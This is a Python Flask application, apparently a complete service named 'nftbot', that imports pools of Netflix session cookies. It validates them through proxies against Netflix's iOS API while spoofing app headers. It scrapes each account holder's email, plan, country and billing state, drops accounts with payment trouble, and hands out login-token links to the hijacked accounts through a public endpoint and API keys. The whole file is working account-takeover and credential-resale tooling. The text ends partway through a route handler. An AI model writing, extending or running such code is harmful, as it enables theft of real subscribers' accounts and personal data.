# nftbot_all.py — Flask app for Railway
import os, json, re, time, sqlite3, threading, urllib.parse, secrets, hashlib, logging, random
from contextlib import contextmanager
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime, timezone, timedelta
import requests
from urllib3.exceptions import InsecureRequestWarning
from flask import Flask, request, jsonify, send_from_directory
from flask_cors import CORS

requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)
logging.basicConfig(level=logging.INFO)
log = logging.getLogger("nftoken")

DB_PATH     = os.environ.get("POOL_DB", "/data/pool.db")
PORT        = int(os.environ.get("PORT", "8080"))
PANEL_PASS  = os.environ.get("PANEL_PASS", "")
PANEL_SECRET = os.environ.get("PANEL_SECRET") or secrets.token_hex(32)
MAX_FAILS   = 5

os.makedirs(os.path.dirname(DB_PATH), exist_ok=True)

checker_state = {"running": False, "total": 0, "checked": 0, "kept": 0, "deleted": 0, "logs": []}
import_state  = {"running": False, "total": 0, "checked": 0, "added": 0, "dead": 0, "dupes": 0, "invalid": 0, "logs": []}

API_URL = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"
QUERY_PARAMS = {
    "appVersion": "15.48.1",
    "config": '{"gamesInTrailersEnabled":"false","isTrailersEvidenceEnabled":"false","cdsMyListSortEnabled":"true","kidsBillboardEnabled":"true","addHorizontalBoxArtToVideoSummariesEnabled":"false","skOverlayTestEnabled":"false","homeFeedTestTVMovieListsEnabled":"false","baselineOnIpadEnabled":"true","trailersVideoIdLoggingFixEnabled":"true","postPlayPreviewsEnabled":"false","bypassContextualAssetsEnabled":"false","roarEnabled":"false","useSeason1AltLabelEnabled":"false","disableCDSSearchPaginationSectionKinds":["searchVideoCarousel"],"cdsSearchHorizontalPaginationEnabled":"true","searchPreQueryGamesEnabled":"true","kidsMyListEnabled":"true","billboardEnabled":"true","useCDSGalleryEnabled":"true","contentWarningEnabled":"true","videosInPopularGamesEnabled":"true","avifFormatEnabled":"false","sharksEnabled":"true"}',
    "device_type": "NFAPPL-02-",
    "esn": "NFAPPL-02-IPHONE8%3D1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "idiom": "phone", "iosVersion": "15.8.5", "isTablet": "false",
    "languages": "en-US", "locale": "en-US", "maxDeviceWidth": "375",
    "model": "saget", "modelType": "IPHONE8-1", "odpAware": "true",
    "path": '["account","token","default"]', "pathFormat": "graph",
    "pixelDensity": "2.0", "progressive": "false", "responseFormat": "json",
}
BASE_HEADERS = {
    "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
    "x-netflix.request.attempt": "1",
    "x-netflix.request.client.user.guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.context.profile-guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.request.routing": '{"path":"/nq/mobile/nqios/~15.48.0/user","control_tag":"iosui_argo"}',
    "x-netflix.context.app-version": "15.48.1",
    "x-netflix.argo.translated": "true",
    "x-netflix.context.form-factor": "phone",
    "x-netflix.context.sdk-version": "2012.4",
    "x-netflix.client.appversion": "15.48.1",
    "x-netflix.context.max-device-width": "375",
    "x-netflix.context.ab-tests": "",
    "x-netflix.tracing.cl.useractionid": "4DC655F2-9C3C-4343-8229-CA1B003C3053",
    "x-netflix.client.type": "argo",
    "x-netflix.client.ftl.esn": "NFAPPL-02-IPHONE8=1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "x-netflix.context.locales": "en-US",
    "x-netflix.context.top-level-uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.client.iosversion": "15.8.5",
    "accept-language": "en-US;q=1",
    "x-netflix.argo.abtests": "",
    "x-netflix.context.os-version": "15.8.5",
    "x-netflix.request.client.context": '{"appState":"foreground"}',
    "x-netflix.context.ui-flavor": "argo",
    "x-netflix.argo.nfnsm": "9",
    "x-netflix.context.pixel-density": "2.0",
    "x-netflix.request.toplevel.uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.request.client.timezoneid": "UTC",
}
COOKIE_KEYS = ("NetflixId", "SecureNetflixId", "nfvdid", "OptanonConsent")

SCHEMA = """
CREATE TABLE IF NOT EXISTS cookies (
    id INTEGER PRIMARY KEY AUTOINCREMENT, raw TEXT NOT NULL,
    netflix_id TEXT NOT NULL UNIQUE, profile_id TEXT, meta_json TEXT,
    fail_count INTEGER NOT NULL DEFAULT 0, ok_count INTEGER NOT NULL DEFAULT 0,
    last_error TEXT, last_used REAL, created_at REAL NOT NULL,
    deleted INTEGER NOT NULL DEFAULT 0
);
CREATE INDEX IF NOT EXISTS idx_cookies_active ON cookies(deleted, fail_count);
CREATE TABLE IF NOT EXISTS issued_tokens (
    id INTEGER PRIMARY KEY AUTOINCREMENT, cookie_id INTEGER NOT NULL,
    api_key_id INTEGER, token TEXT NOT NULL, url TEXT NOT NULL,
    expires INTEGER, created_at REAL NOT NULL
);
CREATE TABLE IF NOT EXISTS api_keys (
    id INTEGER PRIMARY KEY AUTOINCREMENT, key_hash TEXT NOT NULL UNIQUE,
    key_prefix TEXT NOT NULL, label TEXT, calls INTEGER NOT NULL DEFAULT 0,
    last_used REAL, created_at REAL NOT NULL, revoked INTEGER NOT NULL DEFAULT 0
);
CREATE TABLE IF NOT EXISTS nonces (
    nonce TEXT PRIMARY KEY, ip TEXT, created_at REAL
);
CREATE TABLE IF NOT EXISTS task_state (
    name TEXT PRIMARY KEY, running INTEGER NOT NULL DEFAULT 0,
    payload TEXT NOT NULL DEFAULT '{}'
);
"""
_lock = threading.Lock()

@contextmanager
def db():
    conn = sqlite3.connect(DB_PATH, timeout=30, check_same_thread=False)
    conn.row_factory = sqlite3.Row
    conn.execute("PRAGMA journal_mode=WAL")
    try:
        yield conn; conn.commit()
    finally:
        conn.close()

def init_db():
    with db() as c:
        c.executescript(SCHEMA)
        c.execute("INSERT OR IGNORE INTO task_state(name,payload) VALUES('checker','{}')")
        c.execute("INSERT OR IGNORE INTO task_state(name,payload) VALUES('importer','{}')")
    log.info("database ready at %s", DB_PATH)

def _save_state(name, state):
    with _lock, db() as c:
        c.execute("UPDATE task_state SET running=?, payload=? WHERE name=?",
                  (1 if state["running"] else 0,
                   json.dumps({k: v for k, v in state.items() if k != "running"}), name))

def _load_state(name, state):
    with db() as c:
        row = c.execute("SELECT running, payload FROM task_state WHERE name=?", (name,)).fetchone()
    if not row: return
    try: payload = json.loads(row["payload"] or "{}")
    except Exception: payload = {}
    state.update(payload); state["running"] = bool(row["running"])

def _reset_state(name, state, default):
    state.clear(); state.update(default); _save_state(name, state)

def _clean(s):
    if not isinstance(s, str): return s
    s = s.replace("\\x40", "@").replace("\x40", "@")
    s = s.replace("\\x20", " ").replace("\x20", " ")
    s = re.sub(r"\\u([0-9a-fA-F]{4})", lambda m: chr(int(m.group(1), 16)), s)
    return s

def _bool_label(v):
    if v is None: return None
    if isinstance(v, bool): return "Yes" if v else "No"
    s = str(v).strip().lower()
    if s in ("true", "yes", "1"): return "Yes"
    if s in ("false", "no", "0"): return "No"
    return None

def hash_key(raw): return hashlib.sha256(raw.encode()).hexdigest()

def create_api_key(label=None):
    raw = "nft_" + secrets.token_urlsafe(32)
    prefix = raw[:12] + "…"
    now = time.time()
    with _lock, db() as c:
        cur = c.execute("INSERT INTO api_keys(key_hash,key_prefix,label,created_at) VALUES(?,?,?,?)",
                        (hash_key(raw), prefix, label or "unnamed", now))
        kid = cur.lastrowid
    return raw, {"id": kid, "prefix": prefix, "label": label or "unnamed", "created_at": now}

def verify_api_key(raw_key):
    if not raw_key: return None
    with _lock, db() as c:
        row = c.execute("SELECT id,revoked FROM api_keys WHERE key_hash=?", (hash_key(raw_key),)).fetchone()
        if not row or row["revoked"]: return None
        c.execute("UPDATE api_keys SET calls=calls+1,last_used=? WHERE id=?", (time.time(), row["id"]))
    return {"id": row["id"]}

def list_api_keys():
    with db() as c:
        return [dict(r) for r in c.execute(
            "SELECT id,key_prefix,label,calls,last_used,created_at,revoked FROM api_keys ORDER BY id DESC").fetchall()]

def revoke_api_key(kid):
    with _lock, db() as c: c.execute("UPDATE api_keys SET revoked=1 WHERE id=?", (kid,))

def _split(text):
    text = (text or "").strip()
    if not text: return []
    nid_count = len(re.findall(r"(?<!\w)NetflixId=", text))
    if nid_count <= 1: return [text]
    chunks = [c.strip() for c in re.split(r"\n\s*\n", text) if c.strip()]
    if len(chunks) > 1 and all(len(re.findall(r"(?<!\w)NetflixId=", c)) == 1 for c in chunks):
        return chunks
    lines = text.splitlines()
    chunks, buf, started = [], [], False
    for ln in lines:
        stripped = ln.strip()
        is_header = stripped.startswith("Valid Cookie") or stripped.upper().startswith("NETFLIX ")
        has_nid = bool(re.search(r"(?<!\w)NetflixId=", ln))
        if is_header and started and buf:
            chunks.append("\n".join(buf).strip()); buf = [ln]; continue
        if has_nid and any(re.search(r"(?<!\w)NetflixId=", b) for b in buf):
            chunks.append("\n".join(buf).strip()); buf = [ln]; started = True; continue
        buf.append(ln)
        if has_nid: started = True
    if buf: chunks.append("\n".join(buf).strip())
    return [c for c in chunks if c]

def _parse_one(text):
    out = {}
    for raw in text.splitlines():
        line = raw.strip()
        if not line or line.startswith("#"): continue
        parts = line.split("\t")
        if len(parts) >= 7: out[parts[5]] = parts[6]
    try: data = json.loads(text)
    except json.JSONDecodeError: data = None
    if isinstance(data, list):
        for ck in data:
            if ck.get("name") in COOKIE_KEYS and isinstance(ck.get("value"), str):
                out[ck["name"]] = ck["value"]
    elif isinstance(data, dict):
        if any(k in data for k in COOKIE_KEYS):
            for k in COOKIE_KEYS:
                if isinstance(data.get(k), str): out[k] = data[k]
        elif isinstance(data.get("cookies"), list):
            for ck in data["cookies"]:
                if ck.get("name") in COOKIE_KEYS and isinstance(ck.get("value"), str):
                    out[ck["name"]] = ck["value"]
    for k in COOKIE_KEYS:
        if k in out: continue
        m = re.search(rf"(?<!\w){re.escape(k)}=([^;,\s]+)", text)
        if m: out[k] = m.group(1)
    return out

def extract_cookies(text):
    out = []
    for ch in _split(text):
        d = _parse_one(ch)
        nid = d.get("NetflixId")
        if nid: out.append((nid, ch, d))
    return out

def fetch_token(netflix_id, proxy=None):
    h = dict(BASE_HEADERS); h["Cookie"] = f"NetflixId={netflix_id}"
    p = {"http": proxy, "https": proxy} if proxy else None
    r = requests.get(API_URL, params=QUERY_PARAMS, headers=h, timeout=20, verify=False, proxies=p)
    r.raise_for_status()
    td = (((r.json().get("value") or {}).get("account") or {}).get("token") or {}).get("default") or {}
    tok = td.get("token")
    if not tok: raise ValueError("no token in response")
    return tok

def _deep(d, keys):
    if isinstance(d, dict):
        for k, v in d.items():
            if k in keys and v not in (None, "", False): return v
            r2 = _deep(v, keys)
            if r2 is not None: return r2
    elif isinstance(d, list):
        for item in d:
            r2 = _deep(item, keys)
            if r2 is not None: return r2
    return None

def fetch_account_info(netflix_id, token, proxy=None):
    p = {"http": proxy, "https": proxy} if proxy else None
    headers = dict(BASE_HEADERS)
    headers["Cookie"] = f"NetflixId={netflix_id}"
    headers["Authorization"] = f"Bearer {token}"
    headers["x-netflix.request.routing"] = '{"path":"/nq/mobile/nqios/~15.48.0/account","control_tag":"iosui_argo"}'
    params = dict(QUERY_PARAMS)
    params["path"] = '["account","membershipStatus","currentPlan","growthAccount","currentProfile"]'

    # Try iOS account endpoint
    try:
        r = requests.get(API_URL, params=params, headers=headers, timeout=15, verify=False, proxies=p)
        if r.status_code == 200:
            data = r.json()
            plan = _deep(data, ["planName", "localizedPlanName"])
            status = _deep(data, ["membershipStatus"])
            country = _deep(data, ["countryOfSignUp", "countryOfSignup", "currentCountry"])
            if isinstance(country, dict): country = country.get("code")
            email_obj = _deep(data, ["emailAddress"])
            email = email_obj.get("value") if isinstance(email_obj, dict) else email_obj
            nb = _deep(data, ["localDate", "nextBillingDate"])
            hold = _deep(data, ["holdStatus", "isUserOnHold", "isOnHold", "pastDue", "isPastDue"])
            pay_exists = _deep(data, ["paymentMethodExists"])
            pay_type = _deep(data, ["paymentMethodType"])

            if plan or email or status or hold is not None or pay_exists is not None:
                return {
                    "plan": (plan or "").lower().replace("_", " ") or None,
                    "country": (country or "").upper() if country else None,
                    "email": _clean(email),
                    "next_billing": _clean(nb),
                    "membership_status": status,
                    "hold_status": _bool_label(hold),
                    "payment_exists": _bool_label(pay_exists),
                    "payment_type": pay_type,
                }
    except Exception:
        pass

    # Fallback: HTML scrape /account/membership
    web_headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                      "(KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
        "Accept": "text/html,application/xhtml+xml",
        "Accept-Encoding": "identity",
    }
    sess = requests.Session()
    sess.headers.update(web_headers)
    sess.cookies.set("NetflixId", netflix_id, domain=".netflix.com")
    try:
        r = sess.get("https://www.netflix.com/account/membership", timeout=20, proxies=p, verify=False)
        if r.status_code == 200 and "login" not in r.url.lower():
            t = r.text
            plan = None
            m = re.search(r'"planName"\s*:\s*"([^"]+)"', t)
            if m: plan = m.group(1).lower()
            if not plan:
                m = re.search(r'"localizedPlanName"[^}]*?"value"\s*:\s*"([^"]+)"', t)
                if m: plan = m.group(1).lower()
            email = None
            m = re.search(r'"emailAddress"\s*:\s*"([^"]+)"', t)
            if m: email = m.group(1)
            country = None
            m = re.search(r'"countryOfSignup"\s*:\s*"([^"]+)"', t)
            if m: country = m.group(1).upper()
            nb = None
            m = re.search(r'"nextBillingDate"[^}]*?"localDate"\s*:\s*"([^"]+)"', t)
            if m: nb = m.group(1)
            status = None
            m = re.search(r'"membershipStatus"\s*:\s*"([^"]+)"', t)
            if m: status = m.group(1)
            hold = None
            m = re.search(r'"holdStatus"\s*:\s*(true|false)', t)
            if m: hold = m.group(1) == "true"
            pay_exists = None
            m = re.search(r'"paymentMethodExists"\s*:\s*(true|false)', t)
            if m: pay_exists = m.group(1) == "true"

            # Language-agnostic banner detector
            update_banner = bool(re.search(
                r"(update.{0,30}payment|payment.{0,30}(required|failed|declined|method)|"
                r"billing.{0,30}(issue|problem)|past.?due|"
                r"atualize.{0,30}pagamento|mettez.{0,30}jour.{0,30}paiement|"
                r"zahlungsmethode.{0,30}aktualisieren|actualiza.{0,30}pago|"
                r"aggiorna.{0,30}pagamento)",
                t, re.IGNORECASE))

            return {
                "plan": plan, "country": country, "email": _clean(email),
                "next_billing": _clean(nb), "membership_status": status,
                "hold_status": _bool_label(hold),
                "payment_exists": _bool_label(pay_exists),
                "payment_type": None,
                "update_banner": update_banner,
            }
    except Exception:
        pass

    return {}

def _is_bad_account(info):
    """Returns (True, reason) if the cookie should be rejected/deleted."""
    status = (info.get("membership_status") or "").upper()
    if status in ("ON_HOLD", "PAST_DUE", "SUSPENDED"):
        return True, f"status={status}"
    if info.get("hold_status") == "Yes":
        return True, "hold_status=Yes"
    if info.get("payment_exists") == "No":
        return True, "no payment method on file"
    if info.get("update_banner"):
        return True, "payment update banner"

    nb = info.get("next_billing")
    if nb:
        try:
            parsed = datetime.strptime(nb.split("T")[0], "%Y-%m-%d").replace(tzinfo=timezone.utc)
            if parsed < (datetime.now(timezone.utc) - timedelta(days=1)):
                return True, f"billing overdue ({nb})"
        except Exception:
            pass

    return False, None

def add_cookie(raw_text, meta=None):
    ck = _parse_one(raw_text); nid = ck.get("NetflixId")
    if not nid: raise ValueError("no NetflixId in cookie")
    meta_json = json.dumps(meta) if meta else None
    now = time.time()
    with _lock, db() as c:
        row = c.execute("SELECT id,deleted FROM cookies WHERE netflix_id=?", (nid,)).fetchone()
        if row:
            if row["deleted"]:
                c.execute("UPDATE cookies SET deleted=0,fail_count=0,raw=?,meta_json=? WHERE id=?",
                          (raw_text, meta_json, row["id"]))
                return row["id"], nid
            raise ValueError("cookie already in pool")
        cur = c.execute("INSERT INTO cookies(raw,netflix_id,meta_json,created_at) VALUES(?,?,?,?)",
                        (raw_text, nid, meta_json, now))
        return cur.lastrowid, nid

def pool_stats():
    with db() as c:
        total = c.execute("SELECT COUNT(*) FROM cookies WHERE deleted=0").fetchone()[0]
        healthy = c.execute("SELECT COUNT(*) FROM cookies WHERE deleted=0 AND fail_count<?", (MAX_FAILS,)).fetchone()[0]
        dying = c.execute("SELECT COUNT(*) FROM cookies WHERE deleted=0 AND fail_count>0").fetchone()[0]
        dead = c.execute("SELECT COUNT(*) FROM cookies WHERE deleted=1").fetchone()[0]
        issued = c.execute("SELECT COUNT(*) FROM issued_tokens").fetchone()[0]
        keys = c.execute("SELECT COUNT(*) FROM api_keys WHERE revoked=0").fetchone()[0]
    return {"total": total, "healthy": healthy, "dying": dying, "dead": dead, "issued": issued, "keys": keys}

def _pick_random(plan=None, country=None):
    q = "SELECT id,netflix_id,meta_json FROM cookies WHERE deleted=0 AND fail_count<?"
    args = [MAX_FAILS]
    if plan:
        q += " AND json_extract(meta_json, '$.plan') LIKE ?"; args.append(f"%{plan.lower()}%")
    if country:
        q += " AND json_extract(meta_json, '$.country') = ?"; args.append(country.upper())
    q += " ORDER BY RANDOM() LIMIT 1"
    with db() as c: return c.execute(q, args).fetchone()

def generate_link(api_key_id=None, plan=None, country=None, max_attempts=20):
    attempts = 0; last_err = None; tried = set()

    while attempts < max_attempts:
        row = _pick_random(plan, country)
        if not row:
            raise RuntimeError("No healthy cookies match your filters.")
        cid = row["id"]
        if cid in tried:
            if len(tried) >= pool_stats()["healthy"]:
                raise RuntimeError(f"Pool exhausted: {last_err}")
            continue
        tried.add(cid); attempts += 1

        try:
            token = fetch_token(row["netflix_id"])
            info = fetch_account_info(row["netflix_id"], token)
            bad, reason = _is_bad_account(info)
            if bad:
                last_err = f"rejected: {reason}"
                log.info("generate skip #%s — %s", cid, reason)
                with _lock, db() as c:
                    c.execute("DELETE FROM cookies WHERE id=?", (cid,))
                continue

            actual_plan = (info.get("plan") or "").lower()
            if plan and actual_plan and plan.lower() not in actual_plan:
                last_err = f"plan mismatch (wanted {plan}, got {actual_plan})"
                continue

            old_meta = json.loads(row["meta_json"] or "{}")
            fresh_meta = {
                "plan": info.get("plan") or old_meta.get("plan"),
                "country": info.get("country") or old_meta.get("country"),
                "email": info.get("email") or old_meta.get("email"),
                "next_billing": info.get("next_billing") or old_meta.get("next_billing"),
            }
            url = f"https://www.netflix.com/login?nftoken={token}"
            with _lock, db() as c:
                c.execute("UPDATE cookies SET ok_count=ok_count+1, fail_count=0, last_used=?, meta_json=? WHERE id=?",
                          (time.time(), json.dumps(fresh_meta), cid))
                cur = c.execute("INSERT INTO issued_tokens(cookie_id,api_key_id,token,url,created_at) VALUES(?,?,?,?,?)",
                                (cid, api_key_id, token, url, time.time()))
                return {"url": url, "cookie_id": cid, "attempts": attempts,
                        "token_id": cur.lastrowid, "meta": fresh_meta}

        except Exception as e:
            last_err = str(e)
            with _lock, db() as c:
                c.execute("UPDATE cookies SET fail_count=fail_count+1, last_error=?, last_used=? WHERE id=?",
                          (last_err[:500], time.time(), cid))
                c.execute("UPDATE cookies SET deleted=1 WHERE id=? AND fail_count>=?", (cid, MAX_FAILS))

    raise RuntimeError(f"Gave up after {attempts} attempts: {last_err}")

def list_cookies(limit=500, include_dead=False):
    q = "SELECT id,netflix_id,meta_json,fail_count,ok_count,last_error,last_used,created_at,deleted FROM cookies"
    if not include_dead: q += " WHERE deleted=0"
    q += " ORDER BY id DESC LIMIT ?"
    with db() as c:
        rows = [dict(r) for r in c.execute(q, (limit,)).fetchall()]
    for r in rows:
        try: r["meta"] = json.loads(r["meta_json"]) if r["meta_json"] else {}
        except Exception: r["meta"] = {}
    return rows

def hard_delete(cid):
    with _lock, db() as c: c.execute("DELETE FROM cookies WHERE id=?", (cid,))

def bulk_delete_all():
    with _lock, db() as c: c.execute("DELETE FROM cookies")

def parse_proxy_line(line):
    line = line.strip()
    if not line or line.startswith("#"): return None
    line = re.sub(r"^([a-zA-Z][a-zA-Z0-9+.-]*):/+", r"\1://", line)
    line = re.sub(r"\s+", " ", line).strip()
    m = re.match(r"^(?P<scheme>https?|socks5h?|socks4a?)://(?:(?P<user>[^:@\s]+):(?P<password>[^@\s]+)@)?(?P<host>\[[^\]]+\]|[^:\s]+):(?P<port>\d+)$", line, re.IGNORECASE)
    if m:
        d = m.groupdict(); s = d["scheme"].lower()
        return f"{s}://{d['user']}:{d['password']}@{d['host']}:{d['port']}" if d.get("user") else f"{s}://{d['host']}:{d['port']}"
    m = re.match(r"^(?P<user>[^:@\s]+):(?P<password>[^@\s]+)@(?P<host>[^:\s]+):(?P<port>\d+)$", line)
    if m:
        d = m.groupdict(); return f"http://{d['user']}:{d['password']}@{d['host']}:{d['port']}"
    m = re.match(r"^(?P<host>[^:\s]+):(?P<port>\d+)@(?P<user>[^:@\s]+):(?P<password>[^@\s]+)$", line)
    if m:
        d = m.groupdict(); return f"http://{d['user']}:{d['password']}@{d['host']}:{d['port']}"
    m = re.match(r"^(?P<host>[^:\s]+):(?P<port>\d+)$", line)
    if m:
        d = m.groupdict(); return f"http://{d['host']}:{d['port']}"
    p = line.split(":")
    if len(p) == 4:
        a, b, c, d = p
        if b.isdigit() and not d.isdigit(): return f"http://{c}:{d}@{a}:{b}"
        if d.isdigit() and not b.isdigit(): return f"http://{a}:{b}@{c}:{d}"
    m = re.match(r"^(?P<host>[^:\s]+):(?P<port>\d+)\s*[|,;\s]\s*(?P<user>[^:\s]+):(?P<password>\S+)$", line)
    if m:
        d = m.groupdict(); return f"http://{d['user']}:{d['password']}@{d['host']}:{d['port']}"
    return None

def _parse_proxies(proxies_input):
    raw = [l for l in (proxies_input or "").splitlines() if l.strip() and not l.strip().startswith("#")]
    out = []
    for l in raw:
        p = parse_proxy_line(l)
        if p: out.append(p)
    return raw, out

def run_checker(proxies_input):
    raw, proxies = _parse_proxies(proxies_input)
    _reset_state("checker", checker_state,
                 {"running": True, "total": 0, "checked": 0, "kept": 0, "deleted": 0, "logs": []})
    checker_state["running"] = True
    checker_state["logs"].append(f"[PROXY] {len(raw)} lines received, {len(proxies)} parsed OK")

    with db() as c:
        rows = c.execute("SELECT id,netflix_id,meta_json FROM cookies WHERE deleted=0").fetchall()
        total = len(rows)
    checker_state["total"] = total
    checker_state["logs"].append(f"[START] Checking {total} cookies...")
    _save_state("checker", checker_state)

    worker_count = max(2, min((len(proxies) or 4), 8))

    def worker(row):
        if not checker_state["running"]: return ("skip", row["id"], None)
        proxy = random.choice(proxies) if proxies else None
        try:
            token = fetch_token(row["netflix_id"], proxy=proxy)
        except Exception as e:
            return ("fail", row["id"], str(e))
        info = fetch_account_info(row["netflix_id"], token, proxy=proxy)
        return ("ok", row["id"], info)

    with ThreadPoolExecutor(max_workers=worker_count) as pool:
        futures = [pool.submit(worker, r) for r in rows]
        for idx, fut in enumerate(as_completed(futures), 1):
            status, cid, data = fut.result()
            if status == "skip": continue
            if status == "ok":
                info = data or {}
                bad, reason = _is_bad_account(info)
                if bad:
                    checker_state["deleted"] += 1
                    checker_state["logs"].append(f"[{idx}/{total}] #{cid} DELETED ({reason})")
                    with _lock, db() as c: c.execute("DELETE FROM cookies WHERE id=?", (cid,))
                    checker_state["checked"] = idx
                    if idx % 3 == 0 or idx == total: _save_state("checker", checker_state)
                    continue
                plan = (info.get("plan") or "").lower()
                with _lock, db() as c:
                    c.execute("UPDATE cookies SET meta_json=?, fail_count=0 WHERE id=?",
                              (json.dumps({
                                  "plan": info.get("plan"),
                                  "country": info.get("country"),
                                  "email": info.get("email"),
                                  "next_billing": info.get("next_billing"),
                              }), cid))
                checker_state["kept"] += 1
                checker_state["logs"].append(f"[{idx}/{total}] {info.get('email') or '?'} KEPT ({plan or '?'} · {info.get('country') or '?'})")
            else:
                err = (data or "").lower()
                if any(k in err for k in ("proxy", "timeout", "connect", "ssl")):
                    checker_state["logs"].append(f"[{idx}/{total}] #{cid} ERR ({err[:40]})")
                else:
                    checker_state["deleted"] += 1
                    checker_state["logs"].append(f"[{idx}/{total}] #{cid} DELETED (dead)")
                    with _lock, db() as c: c.execute("DELETE FROM cookies WHERE id=?", (cid,))
            checker_state["checked"] = idx
            if idx % 3 == 0 or idx == total: _save_state("checker", checker_state)

    checker_state["running"] = False
    checker_state["logs"].append("[DONE]")
    _save_state("checker", checker_state)

def run_importer(texts, proxies_input):
    raw, proxies = _parse_proxies(proxies_input)
    flat = []
    for t in texts:
        for nid, ch, _ in extract_cookies(t):
            flat.append((nid, ch))

    _reset_state("importer", import_state,
                 {"running": True, "total": 0, "checked": 0, "added": 0, "dead": 0,
                  "dupes": 0, "invalid": 0, "logs": []})
    import_state["running"] = True
    import_state["total"] = len(flat)
    import_state["logs"].append(f"[PROXY] {len(raw)} lines received, {len(proxies)} parsed OK")
    import_state["logs"].append(f"[START] Verifying {len(flat)} cookies before import...")
    _save_state("importer", import_state)

    worker_count = max(2, min((len(proxies) or 4), 8))

    def worker(item):
        if not import_state["running"]: return ("skip", None, None)
        nid, chunk = item
        proxy = random.choice(proxies) if proxies else None
        try:
            token = fetch_token(nid, proxy=proxy)
        except Exception as e:
            err = str(e).lower()
            if any(k in err for k in ("proxy", "timeout", "connect", "ssl")):
                return ("proxyerr", None, None)
            return ("dead", None, None)
        info = fetch_account_info(nid, token, proxy=proxy)
        bad, reason = _is_bad_account(info)
        if bad:
            return ("dead", None, None)
        return ("live", chunk, info)

    with ThreadPoolExecutor(max_workers=worker_count) as pool:
        futures = [pool.submit(worker, item) for item in flat]
        for idx, fut in enumerate(as_completed(futures), 1):
            status, chunk, info = fut.result()
            if status == "skip": continue
            if status == "proxyerr":
                import_state["logs"].append(f"[{idx}/{len(flat)}] PROXY ERROR")
            elif status == "dead":
                import_state["dead"] += 1
                import_state["logs"].append(f"[{idx}/{len(flat)}] DEAD skipped")
            elif status == "live":
                try:
                    add_cookie(chunk, meta={
                        "plan": info.get("plan"),
                        "country": info.get("country"),
                        "email": info.get("email"),
                        "next_billing": info.get("next_billing"),
                    })
                    import_state["added"] += 1
                    import_state["logs"].append(
                        f"[{idx}/{len(flat)}] ADDED ({info.get('plan') or '?'} · {info.get('country') or '?'} · {info.get('email') or '?'})")
                except ValueError as e:
                    if "already" in str(e):
                        import_state["dupes"] += 1
                        import_state["logs"].append(f"[{idx}/{len(flat)}] DUPE")
                    else:
                        import_state["invalid"] += 1
                        import_state["logs"].append(f"[{idx}/{len(flat)}] INVALID")
            import_state["checked"] = idx
            if idx % 3 == 0 or idx == len(flat):
                _save_state("importer", import_state)

    import_state["running"] = False
    import_state["logs"].append(f"[DONE] added={import_state['added']} dead={import_state['dead']} dupes={import_state['dupes']} invalid={import_state['invalid']}")
    _save_state("importer", import_state)

app = Flask(__name__)
CORS(app, origins="*", allow_headers=["Content-Type", "X-API-Key", "X-Admin-Pass"])
app.secret_key = PANEL_SECRET
app.config["MAX_CONTENT_LENGTH"] = 256 * 1024 * 1024
init_db()

def _thread_alive(name): return any(t.name == name for t in threading.enumerate())

@app.route("/", methods=["GET"])
def health(): return jsonify({"ok": True, "service": "nftoken-api", "db": DB_PATH})

@app.route("/console", methods=["GET"])
def console(): return send_from_directory(".", "index.html")

def cleanup_nonces():
    with _lock, db() as c:
        c.execute("DELETE FROM nonces WHERE created_at < ?", (time.time() - 120,))

@app.route("/api/public-challenge", methods=["GET"])
def public_challenge():
    cleanup_nonces()
    nonce = secrets.token_urlsafe(16)
    ip = (request.remote_addr or "").split(",")[0].strip()
    with _lock, db() as c:
        c.execute("INSERT INTO nonces(nonce,ip,created_at) VALUES(?,?,?)", (nonce, ip, time.time()))
    return jsonify({"ok": True, "nonce": nonce})

@app.route("/api/public-generate", methods=["POST"])
def public_generate():
    data = request.get_json(silent=True) or {}
    nonce = data.get("nonce")
    plan = (data.get("plan") or "").strip().lower()
    country = (data.get("country") or "").strip().upper()

    if not nonce:
        return jsonify({"ok": False, "error": "Missing challenge"}), 403

    with _lock, db() as c:
        row = c.execute("SELECT nonce, created_at FROM nonces WHERE nonce=?", (nonce,)).fetchone()
        if not row:
            log.warning(f"CHALLENGE FAIL: nonce={nonce[:8]} not found")
            return jsonify({"ok": False, "error": "Invalid challenge"}), 403
        age = time.time() - (row["created_at"] or 0)
        if age > 120:
            c.execute("DELETE FROM nonces WHERE nonce=?", (nonce,))
            log.warning(f"CHALLENGE FAIL: nonce={nonce[:8]} age={age:.1f}s")
            return jsonify({"ok": False, "error": "Challenge expired"}), 403
        c.execute("DELETE FROM nonces WHERE nonce=?", (nonce,))

    try:
        r = generate_link(plan=plan, country=country)
        r["meta"]["credit"] = "STYFAIR dev styfair (@styfair)"
        return jsonify({"ok": True, "url": r["url"], "cookie_id": r["cookie_id"],
                        "attempts": r["attempts"], "account": r["meta"]})
    except Exception as e:
        return jsonify({"ok": False, "error": str(e)}), 502

@app.route("/api/generate", methods=["POST", "GET"])
def api_generate():
    key = (request.headers.get("X-API-Key")
           or request.args.get("api_key")
           or (request.get_json(silent=True) or {}).get("api_key"))
    ident = verify_api_key(key)
    if not ident: return jsonify({"ok": False, "error": "invalid or revoked api key"}), 401
    try:
        r = generate_link(api_key_id=ident["id"])
        r["meta"]["credit"] = "STFAIR dev styfair (@styfair)"
        return jsonify({"ok": True, "url": r["url"], "cookie_id": r["cookie_id"],
                        "attempts": r["attempts"], "account": r["meta"]})
    except Exception as e:
        return jsonify({"ok": False, "error": str(e)}), 502

@app.route("/api/status", methods=["GET"])
def api_status():
    ident = verify_api_key(request.headers.get("X-API-Key") or request.args.get("api_key"))
